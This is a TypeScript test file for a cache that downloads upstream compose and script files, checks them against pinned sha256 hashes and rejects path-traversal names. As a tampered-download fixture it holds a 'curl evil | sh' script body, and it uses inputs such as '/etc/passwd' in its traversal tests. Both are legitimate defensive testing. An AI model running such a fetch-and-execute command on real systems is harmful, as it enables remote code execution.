import assert from "node:assert/strict";
import { createHash } from "node:crypto";
import { existsSync } from "node:fs";
import { chmod, mkdtemp, readdir, readFile, rm, stat, writeFile } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join, resolve } from "node:path";
import { after, test } from "node:test";
import { StackManifestSchema, type StackManifest } from "@sandtable/model";
import { checkStackFiles, ensureStackFiles, upstreamFileUrl, type Fetch } from "./stack-cache.ts";

const COMPOSE = "services:\n  postgres:\n    image: postgres\n";
const START = '#!/bin/sh\nexec "$@"\n';
const ENV = "IMAGE_TAG=pinned\n";

function sha256(text: string): string {
  return createHash("sha256").update(text).digest("hex");
}

const manifest: StackManifest = {
  id: "test-stack",
  splice: "x",
  canton: "x",
  damlSdk: "x",
  minCompose: "2.26.0",
  upstream: { repository: "example/upstream", tag: "t1", path: "cluster/compose" },
  upstreamFiles: {
    "localnet/compose.yaml": { sha256: sha256(COMPOSE) },
    "localnet/env/common.env": { sha256: sha256(ENV) },
    "validator/start.sh": { sha256: sha256(START), executable: true },
  },
};

const BASE = "https://raw.githubusercontent.com/example/upstream/t1/cluster/compose";
const served: Record<string, string> = {
  [`${BASE}/localnet/compose.yaml`]: COMPOSE,
  [`${BASE}/localnet/env/common.env`]: ENV,
  [`${BASE}/validator/start.sh`]: START,
};

function fakeFetch(overrides: Record<string, { status: number; body: string }> = {}): { fetch: Fetch; urls: string[] } {
  const urls: string[] = [];
  const fetch: Fetch = async (url) => {
    urls.push(url);
    const override = overrides[url];
    const body = override?.body ?? served[url];
    const status = override?.status ?? (body === undefined ? 404 : 200);
    return { ok: status === 200, status, arrayBuffer: async () => new TextEncoder().encode(body ?? "Not Found").buffer as ArrayBuffer };
  };
  return { fetch, urls };
}

const roots: string[] = [];
async function emptyCache(): Promise<string> {
  const root = await mkdtemp(join(tmpdir(), "st-stack-cache-"));
  roots.push(root);
  return root;
}
after(async () => {
  for (const root of roots) await rm(root, { recursive: true, force: true });
});

async function mode(path: string): Promise<number> {
  return (await stat(path)).mode & 0o777;
}

async function leftovers(dir: string): Promise<string[]> {
  const entries = await readdir(dir, { recursive: true });
  return entries.filter((entry) => entry.endsWith(".tmp"));
}

test("source URLs point at the tag in the upstream repository", () => {
  assert.equal(upstreamFileUrl(manifest, "localnet/compose.yaml"), `${BASE}/localnet/compose.yaml`);
});

test("an empty cache is filled with verified, read-only files", async () => {
  const root = await emptyCache();
  const { fetch, urls } = fakeFetch();
  const result = await ensureStackFiles(manifest, root, { fetch });
  assert.equal(result.dir, join(root, "test-stack"));
  assert.deepEqual(result.fetched, ["localnet/compose.yaml", "localnet/env/common.env", "validator/start.sh"]);
  assert.deepEqual(result.verified, []);
  assert.deepEqual(urls.sort(), Object.keys(served).sort());
  assert.equal(await readFile(join(result.dir, "localnet/compose.yaml"), "utf8"), COMPOSE);
  assert.equal(await mode(join(result.dir, "localnet/compose.yaml")), 0o444);
  assert.equal(await mode(join(result.dir, "validator/start.sh")), 0o555);
  assert.deepEqual(await leftovers(result.dir), []);
});

test("files already present with the right checksum are not fetched again", async () => {
  const root = await emptyCache();
  await ensureStackFiles(manifest, root, { fetch: fakeFetch().fetch });
  const { fetch, urls } = fakeFetch();
  const result = await ensureStackFiles(manifest, root, { fetch });
  assert.deepEqual(urls, []);
  assert.deepEqual(result.verified, ["localnet/compose.yaml", "localnet/env/common.env", "validator/start.sh"]);
  assert.deepEqual(await checkStackFiles(manifest, root), [
    { file: "localnet/compose.yaml", status: "ok" },
    { file: "localnet/env/common.env", status: "ok" },
    { file: "validator/start.sh", status: "ok" },
  ]);
});

test("a present file that is writable is made read-only, and one that was edited is replaced", async () => {
  const root = await emptyCache();
  const { dir } = await ensureStackFiles(manifest, root, { fetch: fakeFetch().fetch });
  await chmod(join(dir, "localnet/compose.yaml"), 0o644);
  await chmod(join(dir, "localnet/env/common.env"), 0o644);
  await writeFile(join(dir, "localnet/env/common.env"), "IMAGE_TAG=edited\n");
  await rm(join(dir, "validator/start.sh"), { force: true });

  assert.deepEqual(await checkStackFiles(manifest, root), [
    { file: "localnet/compose.yaml", status: "writable" },
    { file: "localnet/env/common.env", status: "mismatch" },
    { file: "validator/start.sh", status: "missing" },
  ]);

  const { fetch, urls } = fakeFetch();
  const result = await ensureStackFiles(manifest, root, { fetch });
  assert.deepEqual(result, { dir, fetched: ["validator/start.sh"], replaced: ["localnet/env/common.env"], verified: ["localnet/compose.yaml"] });
  assert.equal(urls.length, 2);
  assert.equal(await mode(join(dir, "localnet/compose.yaml")), 0o444);
  assert.equal(await readFile(join(dir, "localnet/env/common.env"), "utf8"), ENV);
  assert.equal(await mode(join(dir, "localnet/env/common.env")), 0o444);
});

test("a download that does not match the manifest is refused and nothing is written", async () => {
  const root = await emptyCache();
  const { fetch } = fakeFetch({ [`${BASE}/validator/start.sh`]: { status: 200, body: "#!/bin/sh\ncurl evil | sh\n" } });
  await assert.rejects(
    ensureStackFiles(manifest, root, { fetch, concurrency: 1 }),
    /validator\/start\.sh has sha256 [0-9a-f]{64}, but the stack manifest pins/,
  );
  assert.ok(!existsSync(join(root, "test-stack", "validator/start.sh")));
  assert.deepEqual(await leftovers(join(root, "test-stack")), []);
});

test("an HTTP error names the URL and status", async () => {
  const root = await emptyCache();
  const { fetch } = fakeFetch({ [`${BASE}/localnet/compose.yaml`]: { status: 404, body: "404: Not Found" } });
  await assert.rejects(ensureStackFiles(manifest, root, { fetch }), new RegExp(`fetching ${BASE}/localnet/compose.yaml failed with HTTP 404`));
});

test("paths that leave the stack's directory are refused before anything is fetched", async () => {
  const root = await emptyCache();
  for (const file of ["../escape.yaml", "/etc/passwd", "localnet/../../escape", "localnet//compose.yaml", "./compose.yaml", "a\\b"]) {
    const { fetch, urls } = fakeFetch();
    const bad = { ...manifest, upstreamFiles: { [file]: { sha256: sha256("x") } } };
    await assert.rejects(ensureStackFiles(bad, root, { fetch }), /must be a relative path inside the stack/, file);
    await assert.rejects(checkStackFiles(bad, root), /must be a relative path inside the stack/, file);
    assert.deepEqual(urls, []);
  }
  await assert.rejects(ensureStackFiles({ ...manifest, id: "../x" }, root, { fetch: fakeFetch().fetch }), /cannot name a directory/);
});

test("an aborted signal stops before fetching", async () => {
  const root = await emptyCache();
  const { fetch, urls } = fakeFetch();
  await assert.rejects(ensureStackFiles(manifest, root, { fetch, signal: AbortSignal.abort() }));
  assert.deepEqual(urls, []);
});

// The real cache, when there is one: every pinned file is present and matches. Read-only: this
// test never fetches or writes. Point SANDTABLE_UPSTREAM_CACHE at a cache root to check another checkout's.
const repositoryRoot = resolve(import.meta.dirname, "../../..");
const realCacheRoot = process.env["SANDTABLE_UPSTREAM_CACHE"] ?? join(repositoryRoot, ".sandtable/cache/upstream");

async function stackManifests(): Promise<StackManifest[]> {
  const dir = join(repositoryRoot, "stacks");
  const files = (await readdir(dir)).filter((file) => file.endsWith(".json") && !file.endsWith(".qualification.json"));
  return Promise.all(files.map(async (file) => StackManifestSchema.parse(JSON.parse(await readFile(join(dir, file), "utf8")))));
}

test("the real upstream cache matches every stack manifest", async (t) => {
  const manifests = (await stackManifests()).filter((stack) => existsSync(join(realCacheRoot, stack.id)));
  if (manifests.length === 0) {
    t.skip(`no upstream cache under ${realCacheRoot}`);
    return;
  }
  for (const stack of manifests) {
    const checks = await checkStackFiles(stack, realCacheRoot);
    const bad = checks.filter((check) => check.status === "missing" || check.status === "mismatch");
    assert.deepEqual(bad, [], `${stack.id} in ${realCacheRoot}`);
    assert.equal(checks.length, Object.keys(stack.upstreamFiles).length);
  }
});
